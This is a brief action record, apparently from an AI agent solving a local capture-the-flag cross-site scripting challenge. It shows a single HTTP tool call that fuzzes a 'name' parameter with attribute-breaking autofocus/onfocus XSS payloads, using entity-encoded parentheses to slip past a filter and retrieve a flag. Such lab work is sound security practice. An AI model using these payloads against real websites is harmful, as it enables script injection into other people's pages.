# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 autofocus+onfocus（check.js 主动派发 focus）构造 alert('XSS')，触发 success 分支取 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"keyword":"solution-text","max-body-size":1500,"max-requests":5,"query":{"name":"{{params(p)}}"},"regexp-match":"Congratulations|flag\\{|Oops","timeout":20,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" autofocus onfocus=alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41; x=\"","x\" autofocus onfocus=alert\u0026#40;\u0026quot;XSS\u0026quot;\u0026#41;","x\" autofocus onfocus=alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41;"]}},"identifier":"onfocus_success_payload"}
```

